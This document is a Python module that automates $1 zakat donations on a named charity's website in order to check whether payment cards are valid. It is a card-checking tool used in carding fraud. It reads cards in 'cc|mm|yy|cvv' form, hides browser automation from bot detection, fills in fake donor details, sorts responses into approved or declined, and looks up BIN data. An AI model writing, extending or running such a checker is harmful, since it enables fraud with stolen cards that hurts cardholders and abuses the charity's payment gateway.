"""
Hidaya Gateway Module
Automates the donation process on hidaya.org to check card validity
"""

import requests
import time
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import Select
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.chrome.options import Options
import json
import re


class HidayaGateway:
    """
    Handles automated donation process on hidaya.org
    Steps:
    1. Select Donation Type (Zakat Distribution)
    2. Select Country (USA) and Amount ($1)
    3. Fill Address Information
    4. Enter Payment Details (Card)
    5. Submit and Capture Response
    """
    
    def __init__(self):
        self.base_url = "https://donation.hidaya.org"
        self.donation_url = f"{self.base_url}/donation.aspx"
        self.payment_url = f"{self.base_url}/payment.aspx"
        self.summary_url = f"{self.base_url}/Summary.aspx"
        self.response_url = f"{self.base_url}/response.aspx"
        
    def setup_driver(self):
        """Initialize Selenium WebDriver with Chrome"""
        chrome_options = Options()
        chrome_options.add_argument("--no-sandbox")
        chrome_options.add_argument("--disable-dev-shm-usage")
        chrome_options.add_argument("--disable-blink-features=AutomationControlled")
        chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
        chrome_options.add_experimental_option('useAutomationExtension', False)
        
        driver = webdriver.Chrome(options=chrome_options)
        return driver
    
    def fetch_bin(self, bin_number):
        """Fetch BIN info using antipublic API"""
        try:
            res = requests.get(f"https://bins.antipublic.cc/bins/{bin_number}", timeout=8)
            if res.status_code == 200:
                data = res.json()
                return {
                    "scheme": data.get("brand", "N/A").upper(),
                    "brand": data.get("level", "N/A"),
                    "type": data.get("type", "N/A").title(),
                    "bank": data.get("bank", "N/A"),
                    "country": data.get("country_name", "N/A"),
                    "emoji": data.get("country_flag", "🏳️")
                }
        except:
            pass
        return {
            "scheme": "N/A", "brand": "N/A", "type": "N/A",
            "bank": "N/A", "country": "N/A", "emoji": "🏳️"
        }
    
    def process_card(self, card_data):
        """
        Process card through hidaya.org donation flow
        card_data format: "cc|mm|yy|cvv"
        """
        try:
            # Parse card data
            parts = card_data.split("|")
            if len(parts) != 4:
                return {
                    "cc": card_data,
                    "status": "❌ Invalid Format",
                    "response": "Card format should be: cc|mm|yy|cvv",
                    "bin": {}
                }
            
            cc, mm, yy, cvv = parts
            bin_number = cc[:6]
            
            driver = self.setup_driver()
            
            try:
                # Step 1: Navigate to donation page
                driver.get(self.donation_url)
                time.sleep(3)
                
                # Step 2: Select Zakat Distribution
                # Wait for donation type dropdown and select Zakat
                wait = WebDriverWait(driver, 10)
                
                # Try to find and select Zakat option
                try:
                    # Look for donation type selector
                    donation_selects = driver.find_elements(By.TAG_NAME, "select")
                    if donation_selects:
                        select = Select(donation_selects[0])
                        # Try to find Zakat option
                        options = select.options
                        for option in options:
                            if "zakat" in option.text.lower():
                                select.select_by_visible_text(option.text)
                                break
                    
                    time.sleep(2)
                except Exception as e:
                    print(f"Error selecting donation type: {e}")
                
                # Step 3: Select Country (USA) and Amount ($1)
                try:
                    # Find country dropdown
                    country_selects = driver.find_elements(By.TAG_NAME, "select")
                    if len(country_selects) > 1:
                        select_country = Select(country_selects[1])
                        select_country.select_by_value("US")
                    
                    # Find amount field
                    amount_inputs = driver.find_elements(By.TAG_NAME, "input")
                    for inp in amount_inputs:
                        if "amount" in inp.get_attribute("name").lower() or "donation" in inp.get_attribute("name").lower():
                            inp.clear()
                            inp.send_keys("1")
                            break
                    
                    time.sleep(2)
                except Exception as e:
                    print(f"Error selecting country/amount: {e}")
                
                # Step 4: Click Add/Continue button
                try:
                    buttons = driver.find_elements(By.TAG_NAME, "button")
                    for btn in buttons:
                        if "add" in btn.text.lower() or "continue" in btn.text.lower():
                            btn.click()
                            time.sleep(3)
                            break
                except Exception as e:
                    print(f"Error clicking add button: {e}")
                
                # Step 5: Fill Address Information (Fake)
                try:
                    # Fill first name
                    first_name_inputs = driver.find_elements(By.NAME, "FirstName")
                    if not first_name_inputs:
                        first_name_inputs = driver.find_elements(By.CSS_SELECTOR, "input[id*='FirstName']")
                    if first_name_inputs:
                        first_name_inputs[0].clear()
                        first_name_inputs[0].send_keys("John")
                    
                    # Fill last name
                    last_name_inputs = driver.find_elements(By.NAME, "LastName")
                    if not last_name_inputs:
                        last_name_inputs = driver.find_elements(By.CSS_SELECTOR, "input[id*='LastName']")
                    if last_name_inputs:
                        last_name_inputs[0].clear()
                        last_name_inputs[0].send_keys("Donor")
                    
                    # Fill email
                    email_inputs = driver.find_elements(By.NAME, "Email")
                    if not email_inputs:
                        email_inputs = driver.find_elements(By.CSS_SELECTOR, "input[id*='Email']")
                    if email_inputs:
                        email_inputs[0].clear()
                        email_inputs[0].send_keys("donor@example.com")
                    
                    # Fill address
                    address_inputs = driver.find_elements(By.NAME, "Address")
                    if not address_inputs:
                        address_inputs = driver.find_elements(By.CSS_SELECTOR, "input[id*='Address']")
                    if address_inputs:
                        address_inputs[0].clear()
                        address_inputs[0].send_keys("123 Main Street")
                    
                    # Fill city
                    city_inputs = driver.find_elements(By.NAME, "City")
                    if not city_inputs:
                        city_inputs = driver.find_elements(By.CSS_SELECTOR, "input[id*='City']")
                    if city_inputs:
                        city_inputs[0].clear()
                        city_inputs[0].send_keys("New York")
                    
                    # Fill state
                    state_inputs = driver.find_elements(By.NAME, "State")
                    if not state_inputs:
                        state_inputs = driver.find_elements(By.CSS_SELECTOR, "input[id*='State']")
                    if state_inputs:
                        state_inputs[0].clear()
                        state_inputs[0].send_keys("NY")
                    
                    # Fill zip code
                    zip_inputs = driver.find_elements(By.NAME, "ZipCode")
                    if not zip_inputs:
                        zip_inputs = driver.find_elements(By.CSS_SELECTOR, "input[id*='ZipCode']")
                    if zip_inputs:
                        zip_inputs[0].clear()
                        zip_inputs[0].send_keys("10001")
                    
                    time.sleep(2)
                except Exception as e:
                    print(f"Error filling address: {e}")
                
                # Step 6: Click Continue to Payment
                try:
                    buttons = driver.find_elements(By.TAG_NAME, "button")
                    for btn in buttons:
                        if "continue" in btn.text.lower() or "next" in btn.text.lower():
                            btn.click()
                            time.sleep(3)
                            break
                except Exception as e:
                    print(f"Error clicking continue: {e}")
                
                # Step 7: Fill Payment Details
                try:
                    # Select Credit Card payment method
                    payment_methods = driver.find_elements(By.NAME, "PaymentMethod")
                    if not payment_methods:
                        payment_methods = driver.find_elements(By.CSS_SELECTOR, "input[type='radio']")
                    
                    for method in payment_methods:
                        if "credit" in method.get_attribute("value").lower():
                            method.click()
                            break
                    
                    time.sleep(1)
                    
                    # Fill Card Number
                    cc_inputs = driver.find_elements(By.NAME, "CardNumber")
                    if not cc_inputs:
                        cc_inputs = driver.find_elements(By.CSS_SELECTOR, "input[id*='CardNumber']")
                    if cc_inputs:
                        cc_inputs[0].clear()
                        cc_inputs[0].send_keys(cc)
                    
                    # Fill Expiry Month
                    exp_month_inputs = driver.find_elements(By.NAME, "ExpiryMonth")
                    if not exp_month_inputs:
                        exp_month_inputs = driver.find_elements(By.CSS_SELECTOR, "input[id*='ExpiryMonth']")
                        if not exp_month_inputs:
                            exp_month_inputs = driver.find_elements(By.CSS_SELECTOR, "select[id*='Month']")
                    if exp_month_inputs:
                        if exp_month_inputs[0].tag_name == "select":
                            Select(exp_month_inputs[0]).select_by_value(mm)
                        else:
                            exp_month_inputs[0].clear()
                            exp_month_inputs[0].send_keys(mm)
                    
                    # Fill Expiry Year
                    exp_year_inputs = driver.find_elements(By.NAME, "ExpiryYear")
                    if not exp_year_inputs:
                        exp_year_inputs = driver.find_elements(By.CSS_SELECTOR, "input[id*='ExpiryYear']")
                        if not exp_year_inputs:
                            exp_year_inputs = driver.find_elements(By.CSS_SELECTOR, "select[id*='Year']")
                    if exp_year_inputs:
                        if exp_year_inputs[0].tag_name == "select":
                            Select(exp_year_inputs[0]).select_by_value(yy)
                        else:
                            exp_year_inputs[0].clear()
                            exp_year_inputs[0].send_keys(yy)
                    
                    # Fill CVV
                    cvv_inputs = driver.find_elements(By.NAME, "CVV")
                    if not cvv_inputs:
                        cvv_inputs = driver.find_elements(By.CSS_SELECTOR, "input[id*='CVV']")
                    if cvv_inputs:
                        cvv_inputs[0].clear()
                        cvv_inputs[0].send_keys(cvv)
                    
                    time.sleep(2)
                except Exception as e:
                    print(f"Error filling payment details: {e}")
                
                # Step 8: Click Continue to Summary
                try:
                    buttons = driver.find_elements(By.TAG_NAME, "button")
                    for btn in buttons:
                        if "continue" in btn.text.lower() or "next" in btn.text.lower():
                            btn.click()
                            time.sleep(3)
                            break
                except Exception as e:
                    print(f"Error clicking continue to summary: {e}")
                
                # Step 9: Submit on Summary Page
                try:
                    buttons = driver.find_elements(By.TAG_NAME, "button")
                    for btn in buttons:
                        if "submit" in btn.text.lower() or "process" in btn.text.lower():
                            btn.click()
                            time.sleep(5)
                            break
                except Exception as e:
                    print(f"Error submitting: {e}")
                
                # Step 10: Capture Response
                current_url = driver.current_url
                page_source = driver.page_source
                
                # Extract response status
                status, response_text = self.parse_response(page_source, current_url)
                
                bin_data = self.fetch_bin(bin_number)
                
                return {
                    "cc": cc,
                    "status": status,
                    "response": response_text,
                    "bin": bin_data
                }
                
            finally:
                driver.quit()
        
        except Exception as e:
            return {
                "cc": card_data,
                "status": "❌ Error",
                "response": f"An error occurred: {str(e)}",
                "bin": {}
            }
    
    def parse_response(self, page_source, current_url):
        """
        Parse the response page to determine card status
        """
        try:
            # Look for success indicators
            if "success" in page_source.lower() or "thank you" in page_source.lower():
                return "✅ Approved", "Payment processed successfully"
            
            # Look for decline indicators
            if "declined" in page_source.lower() or "failed" in page_source.lower():
                # Check for CVV error
                if "cvv" in page_source.lower() or "cvc" in page_source.lower():
                    return "⚠️ CCN", "CVV/CVC verification failed"
                # Check for address error
                if "address" in page_source.lower() or "zip" in page_source.lower():
                    return "⚠️ CCN", "Address/ZIP verification failed"
                return "❌ Declined", "Card was declined"
            
            # Look for error messages
            if "error" in page_source.lower():
                return "❌ Error", "Transaction error occurred"
            
            # Default response
            return "❓ Unknown", "Unable to determine card status"
        
        except Exception as e:
            return "❓ Unknown", f"Error parsing response: {str(e)}"


def process_hidaya_card(card_data):
    """
    Main function to process card through Hidaya gateway
    """
    gateway = HidayaGateway()
    return gateway.process_card(card_data)
